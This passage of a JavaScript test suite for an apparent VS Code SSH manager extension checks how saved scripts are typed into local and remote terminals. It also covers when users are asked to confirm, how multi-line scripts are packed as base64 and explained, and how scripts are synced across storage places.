      assert.deepStrictEqual([term.sent.length, w.written], [4, []], 'Cancel in the list: nothing typed, nothing written');

      // ---- the setting is off: a click types at once, whatever the script is and whatever the terminal is
      w.settings[KEY] = false;
      const merged = await w.catalog.get({ update: false });
      const official = merged.commands.find(x => x.official && x.cmd && !x.placeholders?.length && x.os.includes('linux'));
      const added = merged.commands.find(x => !x.official);
      assert.ok(official && added && added.source.startsWith('custom:'), 'one command of the Market and one of a catalog the user added');
      // more than a list of plain commands, so it is typed packed
      const fresh = await put({ name: 'Never typed before', body: 'cd /tmp\nif [ -d x ]; then pwd; fi' });
      const steps2 = await put({ name: 'Plain steps', body: 'cd /tmp\npwd' });
      for (const where of ['a terminal that is not known', 'a host\'s terminal']) {
        const known = where !== 'a terminal that is not known';
        term = known ? w.session('store-web-1') : w.plain();
        let at = 0;
        for (const [what, ref, isPacked] of [
          ['your own, one plain line', { id: disk.id }, false],
          ['your own, several plain commands', { id: steps2.id }, false],
          ['your own, a block over several lines', { id: fresh.id }, true],
          ['marked destructive', { id: wipe.id }, true],
          ['needs root', { id: restart.id }, true],
          ['from the Market', { id: `${official.source}:cmd:${official.id}` }, undefined],
          // two plain commands: typed as one line that can be read, like any other text of that shape
          ['from a catalog you added', { id: `${added.source}:cmd:${added.id}` }, false],
        ]) {
          reset();
          await c.run(ref, { how: 'paste' });
          assert.ok(quiet(), `${what}, into ${where}: no question`);
          assert.strictEqual(w.said.filter(x => x.kind === 'message').length, 0, `${what}, into ${where}: nothing said`);
          assert.strictEqual(term.sent.length, ++at, `${what}, into ${where}: typed once`);
          assert.strictEqual(term.sent[at - 1][1], false, `${what}, into ${where}: Enter is not pressed`);
          if (isPacked !== undefined) {
            assert.strictEqual(packed(term.sent[at - 1][0]), isPacked, `${what}, into ${where}`);
          }
        }
        // a second time is no different from the first
        reset();
        await type(fresh);
        assert.ok(quiet() && term.sent.length === at + 1, where);
        assert.deepStrictEqual(w.written, [], 'the setting is only read');
      }
      // the same through a host's own list (its "Type into Terminal" button), which goes to that host's terminal
      reset();
      await type(wipe, { hosts: [web] });
      assert.ok(quiet() && packed(term.sent.at(-1)[0]) && term.sent.at(-1)[1] === false);
      assert.strictEqual(w.opened().length, 0, 'nothing was run by any of it');
      // and into a terminal whose session has ended, which is a shell on this computer: the setting says so in as many words.
      // First while ssh might still be starting in it, then when it is clear that the session is over.
      term = w.ended('store-web-1');
      reset();
      await type(disk);
      await type(wipe);
      assert.ok(quiet() && w.said.every(x => x.kind === 'status'), 'no question, nothing said but the note about the packed line');
      assert.deepStrictEqual(term.sent.map(x => [packed(x[0]), x[1]]), [[false, false], [true, false]]);
      const realNow = Date.now;
      Date.now = () => realNow() + 60 * 1000;
      try {
        reset();
        await type(disk);
      } finally {
        Date.now = realNow;
      }
      assert.ok(quiet() && w.said.length === 0);
      assert.deepStrictEqual(term.sent[2], ['df -h', false]);
      assert.strictEqual(c.target(), undefined, 'the terminal is no longer taken for a session on the host');
      assert.deepStrictEqual(w.written, []);

      // a script that is too long to type is neither typed nor run by itself: said, with the offer it always had
      term = w.session('store-web-1');
      reset();
      await type(huge);
      await tick();
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text, x.buttons]),
        [['message', '“Huge” is too long to type into an open session. It can run in a new terminal instead.', ['Run in a New Terminal']]]);
      assert.deepStrictEqual([term.sent, w.opened().length], [[], 0]);
      term = w.plain();
      reset();
      await type(huge);
      await tick();
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text, x.buttons]), [['message', '“Huge” is too long to type into an open session.', []]]);
      assert.deepStrictEqual([term.sent, w.opened().length], [[], 0]);

      // what is not a question stays. A script with a question of its own still asks for the answer, and types it then
      term = w.plain();
      reset();
      await type(asks);
      assert.deepStrictEqual([w.said.filter(x => x.kind === 'box').length, term.sent], [1, []], 'Esc at its question: nothing typed');
      reset();
      w.answers.push(['box', 'nginx']);
      await type(asks);
      assert.ok(quiet());
      assert.deepStrictEqual(term.sent, [['tail -n 20 /var/log/nginx.log', false]]);
      // an answer under a name like a secret is still typed as dots when it is asked for
      reset();
      w.answers.push(['box', 'hunter2']);
      await type(secret);
      assert.deepStrictEqual(w.said.filter(x => x.kind === 'box').map(x => x.password), [true]);
      assert.ok(quiet() && term.sent.length === 2 && term.sent[1][1] === false);
      // a script for Windows servers only, where it is not known what the terminal is connected to
      reset();
      await type(windows);
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text]),
        [['message', '“Windows only” is written for Windows servers only, and it is not known what this terminal is connected to.']]);
      assert.strictEqual(term.sent.length, 2);
      // a script that is no longer there
      reset();
      await c.run({ id: 's_gone' }, { how: 'paste' });
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text]), [['message', 'That script is no longer there.']]);
      // a host with no terminal open to it: said, and not typed into whatever terminal is in front
      reset();
      await type(disk, { hosts: [web] });
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text, x.buttons]), [['message', 'There is no open terminal to store-web-1 to type into.', ['Run in a New Terminal', 'Connect in Terminal']]]);
      assert.strictEqual(term.sent.length, 2);
      // no terminal at all: running is offered, never done by itself
      w.none();
      reset();
      await type(disk);
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text, x.buttons]), [['message', 'No terminal is open to type into. Run the script on a host instead?', ['Run on a Host…']]]);
      assert.deepStrictEqual([w.opened().length, w.picked.length], [0, 0]);

      // ---- running is another thing: it asks as "Show the command and ask first" says, with the switch off as with it on
      term = w.session('store-web-1');
      // a text that was typed without its question was not shown: with the question switched on again, it comes for that text
      const reads = await put({ name: 'Two reads', danger: 'safe', body: 'df -h\nif true; then uptime; fi' });
      reset();
      await type(reads);
      assert.ok(quiet() && term.sent.length === 1 && packed(term.sent[0][0]));
      delete w.settings[KEY];
      reset();
      await type(reads);
      assert.strictEqual(w.said.find(x => x.kind === 'dialog')?.text, 'Type “Two reads” into the terminal of store-web-1?');
      assert.strictEqual(term.sent.length, 1, 'Esc: not typed again');
      w.settings[KEY] = false;
      term = w.session('store-web-1');
      const neverShown = await put({ name: 'Changes things', body: 'touch /tmp/a\ntouch /tmp/b' });
      reset();
      await type(neverShown);
      assert.ok(quiet() && term.sent.length === 1, 'typed without a question');
      // … and that does not count as having been shown: the first run on the host still shows it
      reset();
      await c.run({ id: neverShown.id }, { hosts: [web] });
      d = w.said.find(x => x.kind === 'dialog');
      assert.strictEqual(d.text, 'Run “Changes things” on store-web-1?');
      assert.deepStrictEqual(d.buttons, ['Run'], 'a run has no Don\'t Ask Again');
      assert.strictEqual(w.opened().length, 0, 'Esc: nothing runs');
      // "Run" as what a click does goes to the host of the active terminal: asked as well
      reset();
      await c.run({ id: wipe.id });
      assert.strictEqual(w.said.find(x => x.kind === 'dialog').text, 'Run “Wipe” on store-web-1?');
      assert.strictEqual(w.opened().length, 0);
      // an answer that only the question about typing knows is not a yes to a run
      reset();
      w.answers.push(['dialog', DONT_ASK]);
      await c.run({ id: wipe.id }, { hosts: [web] });
      assert.deepStrictEqual([w.opened().length, w.written], [0, []]);
      // installing an app from the Market: its question every time
      reset();
      const app = merged.apps.find(a => a.official && a.pkg && a.pkg.apt);
      await c.install(app.id, { host: web });
      d = w.said.find(x => x.kind === 'dialog');
      assert.ok(d && d.text === `Install ${app.name} on store-web-1?` && !d.buttons.includes(DONT_ASK), 'an install asks, and has no such button');
      assert.strictEqual(w.opened().length, 0);
      // and a yes still runs
      reset();
      w.answers.push(['dialog', 'Run']);
      await c.run({ id: neverShown.id }, { hosts: [web] });
      assert.strictEqual(w.opened().length, 1);
      assert.strictEqual(w.opened()[0].name, 'Changes things · store-web-1');
    } finally {
      w.close();
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }]);

  waiting.push(['typing into a shell on this computer: the text for this system as it reads; with something else in front, the program that picks', async () => {
    const dir = tmp();
    const w = typingWorld(dir);
    try {
      const c = w.controller;
      const net = (await c.put({ name: 'Network interfaces and IPs', danger: 'safe', body: 'ifconfig', variants: { linux: 'ip address' } })).script;
      const byPm = (await c.put({ name: 'Updates', danger: 'safe', body: 'echo none', variants: { apt: 'apt list --upgradable' } })).script;
      const here = process.platform === 'linux' ? 'ip address' : 'ifconfig';
      w.settings[KEY] = false;
      const asked = [];
      let ps = '4242 4242 4242 /bin/zsh\n';
      c.exec = async (cmd, args) => { asked.push([cmd, ...args]); return { code: 0, stdout: ps, stderr: '' }; };
      const shell = () => w.only(w.terminal('zsh', undefined, 4242));

      // the shell is at its prompt: this computer's text, typed as it reads, without Enter
      let term = shell();
      await c.run({ id: net.id }, { how: 'paste' });
      assert.deepStrictEqual(term.sent, [[here, false]]);
      const PS = ['ps', '-A', '-o', 'pid=', '-o', 'pgid=', '-o', 'tpgid=', '-o', 'comm='];
      assert.deepStrictEqual(asked, [PS, PS], 'asked when the text is picked, and once more right before it is typed');
      assert.strictEqual(w.said.filter(x => x.kind === 'dialog').length, 0);

      // ssh typed by hand, tmux, a container: another program is in front, so where the line lands is not known
      ps = '4242 4242 5150 /bin/zsh\n5150 5150 5150 ssh\n';
      term = shell();
      await c.run({ id: net.id }, { how: 'paste' });
      assert.ok(packed(term.sent[0][0]) && term.sent[0][1] === false);
      assert.ok(unpacked(term.sent[0][0]).includes('uname -s'), 'the program that looks at the system when it runs');

      // an ssh was started in the terminal between picking the text and typing it: the plain text is not typed after all
      let calls = 0;
      c.exec = async () => ({ code: 0, stdout: calls++ === 0 ? '4242 4242 4242 /bin/zsh\n' : '4242 4242 5150 /bin/zsh\n5150 5150 5150 ssh\n', stderr: '' });
      term = shell();
      await c.run({ id: net.id }, { how: 'paste' });
      assert.strictEqual(term.sent.length, 1, 'typed once');
      assert.ok(packed(term.sent[0][0]) && unpacked(term.sent[0][0]).includes('uname -s'), 'the program that finds the system out, not the text for this computer');

      // the list of processes cannot be asked: as before
      c.exec = async () => ({ code: 1, stdout: '', stderr: 'ps: not found' });
      term = shell();
      await c.run({ id: net.id }, { how: 'paste' });
      assert.ok(packed(term.sent[0][0]));

      // a text for a package manager: the family does not tell which one this computer has, so the program picks
      ps = '4242 4242 4242 /bin/zsh\n';
      c.exec = async () => ({ code: 0, stdout: ps, stderr: '' });
      term = shell();
      await c.run({ id: byPm.id }, { how: 'paste' });
      assert.ok(packed(term.sent[0][0]) && unpacked(term.sent[0][0]).includes('uname -s'));

      // a terminal whose process is not known: nothing is asked, and nothing is taken for granted
      term = w.plain();
      await c.run({ id: net.id }, { how: 'paste' });
      assert.ok(packed(term.sent[0][0]));
    } finally {
      w.close();
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }]);

  waiting.push(['a prompt of the Market is typed as plain text: its words by default, or the command of the assistant the settings name', async () => {
    const dir = tmp();
    const w = typingWorld(dir);
    try {
      const c = w.controller;
      const cat = require('../out/catalog');
      w.settings[KEY] = false;
      const merged = await w.catalog.get({ update: false });
      const prompt = merged.commands.find(x => x.id === 'ai-health-check');
      const ref = { id: `${prompt.source}:cmd:${prompt.id}` };
      const words = cat.promptText(prompt.prompt);
      for (const [setting, typed] of [[undefined, words], ['text', words], ['claude', `claude '${words}'`], ['codex', `codex '${words}'`], ['something else', words]]) {
        if (setting === undefined) delete w.settings['sshManager.market.assistant']; else w.settings['sshManager.market.assistant'] = setting;
        w.said.length = 0;
        const term = w.plain();
        await c.run(ref, { how: 'paste' });
        assert.deepStrictEqual(term.sent, [[typed, false]], `${setting}: plain text, without Enter`);
        assert.strictEqual(w.said.filter(x => x.kind === 'dialog').length, 0, `${setting}: nothing to ask about a line that can be read`);
        assert.ok(!w.said.some(x => /base64/.test(x.text ?? '')), `${setting}: nothing is packed`);
      }
      // the same into a host's terminal
      w.settings['sshManager.market.assistant'] = 'claude';
      const session = w.session('store-web-1');
      await c.run(ref, { how: 'paste', hosts: [c.hostByName('store-web-1')] });
      assert.deepStrictEqual(session.sent, [[`claude '${words}'`, false]]);
    } finally {
      w.close();
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }]);

  waiting.push(['typing readable where it can be, and saying plainly what a packed line is', async () => {
    const dir = tmp();
    const w = typingWorld(dir);
    try {
      const c = w.controller;
      w.settings[KEY] = false;
      const plain = (await c.put({ name: 'Update the store', danger: 'safe', body: 'cd /srv/store\ngit pull --ff-only\nnpm ci --omit=dev' })).script;
      const block = (await c.put({ name: 'Check the app', danger: 'safe', body: 'cd /srv\nif [ -d app ]; then ls -la app; fi' })).script;
      const notes = () => w.said.filter(x => x.kind === 'message' && /base64/.test(x.text));

      // a few plain commands, one a line: one readable line with "; " between them, and nothing to explain
      let term = w.plain();
      await c.run({ id: plain.id }, { how: 'paste' });
      assert.deepStrictEqual(term.sent, [['cd /srv/store; git pull --ff-only; npm ci --omit=dev', false]]);
      assert.strictEqual(notes().length, 0);
      assert.ok(!w.said.some(x => x.kind === 'status' && /base64/.test(x.text)));

      // the tests have the note switched off: nothing is said about a packed line either
      term = w.plain();
      await c.run({ id: block.id }, { how: 'paste' });
      assert.ok(packed(term.sent[0][0]));
      assert.strictEqual(notes().length, 0);
      assert.ok(w.said.some(x => x.kind === 'status' && x.text === '“Check the app” was typed as one line of base64. Press Enter in the terminal to run it.'));

      // switched on (as it is for a user): said once in a session, in plain words, with the text one click away
      await w.stateOf(c).update('unused', 1);
      const ctxState = w.contextOf ? w.contextOf(c).globalState : null;
      const fresh = w.another();
      const gs = w.globalState;
      await gs.update('scripts.packedNote.off', undefined);
      w.said.length = 0;
      term = w.plain();
      await fresh.run({ id: block.id }, { how: 'paste' });
      assert.strictEqual(notes().length, 1);
      assert.strictEqual(notes()[0].text, 'What was typed is “Check the app” as one line of base64: the same text in letters and digits, which every shell hands on unchanged. Nothing is added or hidden, and nothing runs until you press Enter.');
      assert.deepStrictEqual(notes()[0].buttons, ['Show Its Text', "Don't Show Again"]);
      term = w.plain();
      await fresh.run({ id: block.id }, { how: 'paste' });
      assert.strictEqual(notes().length, 1, 'once a session');

      // Don't Show Again is kept
      const third = w.another();
      w.said.length = 0;
      w.answers.push(['message', "Don't Show Again"]);
      term = w.plain();
      await third.run({ id: block.id }, { how: 'paste' });
      await new Promise(r => setTimeout(r, 20));
      assert.strictEqual(gs.get('scripts.packedNote.off'), true);
      void ctxState;
    } finally {
      w.close();
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }]);

  waiting.push(['scripts in another place: an answer is checked against what the two places hold at that moment, and an answer given in another window is followed', async () => {
    const dir = tmp();
    const w = typingWorld(dir);
    const tick = () => new Promise(r => setTimeout(r, 20));
    try {
      const at = name => {
        fs.mkdirSync(path.join(dir, name));
        return path.join(fs.realpathSync(path.join(dir, name)), 'ssh-config-scripts.json');
      };
      const one = (id, name) => JSON.stringify({ version: 1, scripts: [{ id, name, body: 'uptime', updated: 5 }] });
      const names = c => c.scripts().map(s => s.name).sort();
      const noted = () => JSON.parse(fs.readFileSync(path.join(dir, 'storage', 'local-settings.json'), 'utf8'));
      const questions = () => w.said.filter(m => m.kind === 'message' && /Bring them over|has scripts too/.test(m.text));
      const fileA = at('place-a');
      const fileB = at('place-b');
      const fileC = at('place-c');
      fs.writeFileSync(fileA, one('s_here000000000000', 'From this computer'));
      // where the file is follows the settings; here the test says it, for every window
      let place = fileA;
      const newWindow = () => {
        const c = w.another();
        c.filePath = () => place;
        return c;
      };
      const first = newWindow();
      assert.deepStrictEqual([names(first), noted().scriptsPlace], [['From this computer'], fileA]);

      // The setting names a place without scripts now. A window that starts after that did not see them move: it asks.
      // While its question is on screen, the window that read them in the place before follows the setting and brings
      // them along, as it always did.
      place = fileB;
      let press;
      w.answers.push(['message', () => new Promise(r => { press = r; })]);
      const second = newWindow();
      assert.deepStrictEqual([names(second), questions().length], [[], 1]);
      assert.deepStrictEqual(questions()[0].buttons, ['Bring Them Over', 'Leave Them There']);
      assert.deepStrictEqual(names(first), ['From this computer']);
      assert.strictEqual(questions().length, 1, 'no question in the window that saw the place change');
      assert.strictEqual(w.log.filter(l => /^Scripts: the scripts of .*place-a.* were brought over to .*place-b/.test(l)).length, 1);
      const brought = fs.readFileSync(fileB, 'utf8');
      press('Leave Them There');
      await tick();
      assert.ok(!w.log.some(l => /were left there/.test(l)), 'the log says what is on disk: they are in the new place');
      assert.strictEqual(w.log.filter(l => /^Scripts: .*place-b.* holds all the scripts of .*place-a.* already/.test(l)).length, 1);
      assert.match(w.said.at(-1).text, /^Your scripts were in .*place-b.* already when you answered: .* Nothing was changed\.$/);
      assert.deepStrictEqual([fs.readFileSync(fileB, 'utf8'), noted().scriptsPlace, noted().scriptsLeft], [brought, fileB, undefined]);
      assert.deepStrictEqual(names(second), ['From this computer']);
      const third = newWindow();
      assert.deepStrictEqual([names(third), questions().length], [['From this computer'], 1]);

      // A place with scripts of its own: every window that looks has the question. "Leave Them There" in the first is the
      // answer for the second, which looks a moment later; nothing is merged, and nothing is asked twice.
      fs.writeFileSync(fileC, one('s_there00000000000', 'From the other computer'));
      const before = [fs.readFileSync(fileB, 'utf8'), fs.readFileSync(fileC, 'utf8')];
      place = fileC;
      w.said.length = 0;
      w.log.length = 0;
      w.answers.push(['message', 'Leave Them There']);
      assert.deepStrictEqual(names(first), ['From the other computer']);
      await tick();
      assert.deepStrictEqual([questions().length, questions()[0].buttons], [1, ['Merge Them', 'Leave Them There']]);
      assert.strictEqual(w.log.filter(l => /^Scripts: the scripts of .*place-b.* were left there\.$/.test(l)).length, 1);
      assert.ok(noted().scriptsLeft.startsWith(`${fileB}\n${fileC}\n`));
      assert.deepStrictEqual(names(second), ['From the other computer']);
      assert.strictEqual(questions().length, 1, 'the second window does not ask');
      assert.strictEqual(w.log.filter(l => /stay there: "Leave Them There" was the answer already, in another window or earlier in this one\./.test(l)).length, 1);
      assert.deepStrictEqual([fs.readFileSync(fileB, 'utf8'), fs.readFileSync(fileC, 'utf8')], before);
      // … but the answer was about these two files. When one of them is another one by the time a window looks, it asks.
      fs.writeFileSync(fileC, JSON.stringify({ version: 1, scripts: [{ id: 's_there00000000000', name: 'From the other computer', body: 'uptime', updated: 5 }, { id: 's_more000000000000', name: 'One more', body: 'w', updated: 6 }] }));
      assert.deepStrictEqual(names(third), ['From the other computer', 'One more']);
      assert.strictEqual(questions().length, 2);
    } finally {
      w.close();
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }]);

  waiting.push(['a Remote-SSH window: its shells are shells on the window\'s host, so a click types at once, for that host\'s system and the terminal\'s shell', async () => {
    const dir = tmp();
    const hex = o => Buffer.from(JSON.stringify(o)).toString('hex');
    const remote = (authority, p = '/srv/app') => ({ scheme: 'vscode-remote', authority, path: p, fsPath: p });
    // VS Code keeps `env.remoteAuthority` for extensions it has a list of: any other gets an error, and so does this one
    const refused = env => Object.defineProperty(env, 'remoteAuthority', {
      configurable: true, get() { throw new Error('Extension CANNOT use API proposal: resolvers.'); },
    });
    /** what happens in the window, for the test to announce */
    const events = {};
    const w = typingWorld(dir, {
      // the alias has capital letters, as the one this was found with: Remote-SSH carries such a name as the hex of a JSON text
      config: [
        // the copies of the starred hosts that this extension writes for Remote-SSH's own list
        '#@favorites-begin generated from the starred hosts below - do not edit this block', 'Host -----------FAVORITES-----------',
        'Host ★starred', '    HostName 203.0.113.77', '#@favorites-end', '',
        '#@host os=ubuntu:24.04:apt:x64:systemd:bash', 'Host Store-Web-1', '    HostName 203.0.113.10', '',
        'Host store-db-1', '    HostName 203.0.113.20', '',
        '#@host os=debian:12:apt:x64:systemd:bash', 'Host files', '    HostName 203.0.113.30', '',
        // reached through another machine
        '#@host os=ubuntu:24.04:apt:x64:systemd:bash', 'Host prod-db', '    HostName 10.0.0.5', '    ProxyJump bastion', '',
        'Host bastion', '    HostName 198.51.100.1', '',
        '#@host fav=1 os=ubuntu:24.04:apt:x64:systemd:bash', 'Host starred', '    HostName 203.0.113.77', '',
      ].join('\n'),
      setup: v => {
        v.env.remoteName = 'ssh-remote';
        refused(v.env);
        v.workspace.workspaceFolders = [{ uri: remote('ssh-remote+' + hex({ hostName: 'Store-Web-1' })) }];
        for (const name of ['document', 'folders', 'tabs', 'terminal', 'terminalState']) {
          events[name] = new v.EventEmitter();
        }
        v.workspace.onDidOpenTextDocument = events.document.event;
        v.workspace.onDidChangeWorkspaceFolders = events.folders.event;
        v.window.tabGroups.onDidChangeTabs = events.tabs.event;
        v.window.onDidOpenTerminal = events.terminal.event;
        v.window.onDidChangeTerminalState = events.terminalState.event;
        // what the Scripts list needs to be drawn
        v.ThemeColor = class { constructor(id) { this.id = id; } };
        v.TreeItem = class { constructor(label, state) { this.label = label; this.collapsibleState = state; } };
        v.TreeItemCollapsibleState = { None: 0, Collapsed: 1, Expanded: 2 };
        v.MarkdownString = class { constructor() { this.value = ''; } appendMarkdown(t) { this.value += t; return this; } };
      },
    });
    const realNow = Date.now;
    try {
      const { vscode, window } = w;
      const c = w.controller;
      const put = async o => (await c.put(o)).script;
      const typeWith = (ctl, s, o = {}) => ctl.run({ id: s.id }, { how: 'paste', ...o });
      const type = (s, o) => typeWith(c, s, o);
      const dialogs = () => w.said.filter(x => x.kind === 'dialog');
      const quiet = () => w.said.filter(x => x.kind === 'dialog' || x.kind === 'list').length === 0;
      const reset = () => { w.said.length = 0; w.answers.length = 0; w.written.length = 0; w.commands.length = 0; };
      const tick = () => new Promise(r => setImmediate(r));
      /** past the moment until which ssh may still be starting in a terminal */
      const later = () => { const at = Date.now(); Date.now = () => at + 60 * 1000; };
      /** a real shell of this computer with nothing running in it: its process id stands for one that a terminal on the server has as well */
      const idle = () => {
        const shell = cp.spawn('sh', ['-c', 'read scm_x'], { stdio: ['pipe', 'ignore', 'ignore'] });
        w.shells.push(shell);
        return shell.pid;
      };
      /** a terminal of the window: one more next to the ones that are there, and the active one */
      const open = (name, options, pid) => {
        const t = w.terminal(name, options, pid);
        window.terminals.push(t);
        window.activeTerminal = t;
        return t;
      };
      /** what VS Code hands this extension for a terminal that another extension host or VS Code itself made: its program and arguments, no more */
      const handed = (o = {}) => ({ name: o.name, shellPath: o.executable, shellArgs: o.args, cwd: o.cwd, env: undefined, hideFromUser: undefined, titleTemplate: undefined });
      /** a shell that the user opened in the window */
      const bash = () => handed({ executable: '/bin/bash' });
      /** what VS Code says is in front in a terminal (1.98 and later) */
      const front = shell => ({ isInteractedWith: true, shell });
      const on = ctl => ctl.target()?.host.alias;
      const NOT_FROM_HERE = 'The active terminal was not opened to a host from here.';
      const web = c.hostByName('Store-Web-1');
      const db = c.hostByName('store-db-1');
      assert.ok(web && db, 'the made-up config is the one that is read');

      const disk = await put({ name: 'Disk space', danger: 'safe', body: 'df -h' });
      const update = await put({ name: 'Update lists', danger: 'safe', body: '', variants: { apt: 'apt-get update', dnf: 'dnf check-update', apk: 'apk update' } });
      const steps = await put({ name: 'Two steps', danger: 'safe', body: 'cd /srv\nif [ -d app ]; then ls -la app; fi' });
      const windows = await put({ name: 'Windows only', body: '', variants: { windows: 'Get-Date' } });
      const stay = await put({ name: 'Look around', danger: 'safe', run: 'stay', body: 'uptime' });

      // ---- a terminal of the window: nobody opened it "to a host from here", and it is a shell on the window's host all the same.
      // Its process id is a number on the server. Here it is one that this computer has too, with no ssh under it.
      let term = open('bash', bash(), idle());
      assert.strictEqual(c.target()?.host, web, 'the host of the window, found by the name in the hex of the folder\'s address');
      assert.strictEqual(c.target().terminal, term);
      assert.strictEqual(c.target().guessed, undefined, 'found by its name');
      await type(disk);
      assert.ok(quiet(), 'no question about the terminal');
      assert.deepStrictEqual(term.sent, [['df -h', false]], 'typed at once, without Enter');
      // the host's system chooses the text …
      reset();
      await type(update);
      assert.ok(quiet());
      assert.deepStrictEqual(term.sent[1], ['apt-get update', false], 'the text for apt, which is what the host has');
      // … and packs it: the question about a packed line is the one of a host's terminal, and it names the host
      reset();
      await type(steps);
      assert.deepStrictEqual(dialogs().map(x => x.text), ['Type “Two steps” into the terminal of Store-Web-1?']);
      assert.strictEqual(term.sent.length, 2, 'Esc: nothing typed');
      reset();
      w.answers.push(['dialog', 'Type Into Terminal']);
      await type(steps);
      assert.deepStrictEqual(term.sent[2], [e.sessionLine('cd /srv\nif [ -d app ]; then ls -la app; fi', { family: 'linux', brew: false, shell: 'bash' }), false], 'packed for a Linux server with bash');
      assert.ok(packed(term.sent[2][0]));
      // a script the host cannot run is not typed: it is known what the terminal is connected to
      reset();
      await type(windows);
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text]), [['message', '“Windows only” is not available for Ubuntu 24.04, which is what Store-Web-1 runs.']]);
      assert.strictEqual(term.sent.length, 3);
      // copying takes the text for that system too
      reset();
      const copied = [];
      vscode.env.clipboard.writeText = text => { copied.push(text); return Promise.resolve(); };
      await c.run({ id: update.id }, { how: 'copy' });
      assert.deepStrictEqual(copied, ['apt-get update']);

      // the line above the Scripts list names the host and its system
      const { createScriptsView } = require('../out/scriptsTree');
      const view = { visible: true, description: undefined, message: undefined, dispose() {} };
      let shown;
      view.onDidChangeVisibility = fn => { shown = fn; return { dispose() {} }; };
      window.createTreeView = () => view;
      const list = createScriptsView({}, c);
      shown();
      assert.deepStrictEqual([view.description, view.message], ['Store-Web-1', 'Runs in: Store-Web-1 · Ubuntu 24.04 · apt']);

      // ---- "Type into Terminal" on a host's row finds the window's terminal, also while another terminal is in front
      // a local terminal that the user opened ("Create New Integrated Terminal (Local)"): not known to be anywhere, as before
      const mine = open('zsh', { cwd: vscode.Uri.file('/Users/me') });
      assert.strictEqual(c.target(), undefined, 'a shell on this computer is not the window\'s host');
      shown();
      assert.strictEqual(view.message, undefined, 'with no terminal to a host in front the list has no line above it');
      reset();
      await type(disk);
      assert.deepStrictEqual(dialogs().map(x => x.text), [NOT_FROM_HERE], 'a local terminal in that window: asked as before');
      assert.deepStrictEqual(mine.sent, []);
      reset();
      await type(disk, { hosts: [web] });
      assert.ok(quiet() && w.said.length === 0);
      assert.deepStrictEqual([term.sent.length, term.sent[3], mine.sent], [4, ['df -h', false], []], 'into the terminal of the window');
      // a second shell of the window, and neither of them in front: which one is meant is not guessed
      const second = open('bash', bash());
      window.activeTerminal = mine;
      reset();
      await type(disk, { hosts: [web] });
      await tick();
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text, x.buttons]),
        [['message', 'This window has more than one terminal on Store-Web-1. Click into the one to type into, then try again.', []]]);
      assert.deepStrictEqual([term.sent.length, second.sent], [4, []]);
      // the one in front is the one, also when it is the older one
      window.activeTerminal = term;
      reset();
      await type(disk, { hosts: [web] });
      assert.ok(quiet() && w.said.length === 0);
      assert.deepStrictEqual([term.sent.length, second.sent], [5, []]);
      window.activeTerminal = second;
      await type(disk, { hosts: [web] });
      assert.deepStrictEqual([term.sent.length, second.sent], [5, [['df -h', false]]]);
      second.exitStatus = { code: 0 };
      // another host has no terminal here
      reset();
      await type(disk, { hosts: [db] });
      await tick();
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text]), [['message', 'There is no open terminal to store-db-1 to type into.']]);

      // ---- What is not known to be a shell with a prompt is not typed into by itself. A terminal that another extension host
      // or VS Code itself made arrives with its program and arguments only: no sign that an extension draws it.
      const notShells = {
        'drawn by an extension of this extension host': { name: 'Task', pty: {} },
        'drawn by an extension on the server': handed({ name: 'Serial Monitor' }),
        'a task that runs in a shell': handed({ name: 'Task - watch', executable: '/bin/bash', args: ['-c', 'npm run watch'], cwd: '/srv/app' }),
        'a task that is a program': handed({ name: 'Task - build', executable: 'npm', args: ['run', 'build'] }),
        'a program that is no shell': handed({ executable: '/usr/bin/htop' }),
        'ssh to a third machine': handed({ name: 'jump', executable: '/usr/bin/ssh', args: ['third'] }),
        'a container': handed({ executable: 'docker', args: ['exec', '-it', 'web', 'bash'] }),
        'no program told, and nothing said about what is in front': handed({}),
      };
      for (const [what, options] of Object.entries(notShells)) {
        const sentBefore = term.sent.length;
        const t = open(options.name ?? 'bash', options);
        assert.strictEqual(c.target(), undefined, what);
        reset();
        await type(disk);
        assert.deepStrictEqual(dialogs().map(x => x.text), [NOT_FROM_HERE], what);
        // "Type into Terminal" on the host's row does not take it for the host's either, newest as it is: the one shell gets the text
        reset();
        await type(disk, { hosts: [web] });
        assert.ok(quiet() && w.said.length === 0, what);
        assert.deepStrictEqual([t.sent, term.sent.length - sentBefore], [[], 1], what);
        t.exitStatus = { code: 0 };
      }
      // where VS Code says what is in front in a terminal, a shell there makes it one …
      const told = open('bash', handed({}));
      told.state = { isInteractedWith: false, shell: undefined };
      assert.strictEqual(c.target(), undefined);
      told.state = front('zsh');
      assert.strictEqual(c.target()?.host, web);
      // … and a program that is no shell, started in a shell, makes it none for as long as it is in front
      told.state = front('python');
      assert.strictEqual(c.target(), undefined);
      told.exitStatus = { code: 0 };
      window.activeTerminal = term;
      let redrawn = 0;
      const watching = c.onDidChangeTarget(() => redrawn++);
      term.state = front('node');
      events.terminalState.fire(term);
      assert.deepStrictEqual([c.target(), redrawn], [undefined, 1], 'the line above the list is told when that changes');
      shown();
      assert.strictEqual(view.message, undefined);
      term.state = front('bash');
      events.terminalState.fire(term);
      shown();
      assert.deepStrictEqual([c.target()?.host, redrawn, view.message], [web, 2, 'Runs in: Store-Web-1 · Ubuntu 24.04 · apt']);
      watching.dispose();
      delete term.state;

      // ---- The line is made for the shell of the terminal: in a Remote-SSH window that is the shell of VS Code's terminal
      // profile for the server, not the login shell that the lookup of the host saw (bash here).
      const logs = await put({ name: 'Old logs', danger: 'safe', body: 'ls /var/log/*.gz' });
      const sentSoFar = term.sent.length;
      reset();
      await type(logs);
      assert.ok(quiet());
      assert.deepStrictEqual(term.sent.at(-1), ['ls /var/log/*.gz', false], 'bash reads it as sh does: typed as it is');
      const zsh = open('zsh', handed({ executable: '/usr/bin/zsh', args: ['-l'] }));
      reset();
      w.answers.push(['dialog', 'Type Into Terminal']);
      await type(logs);
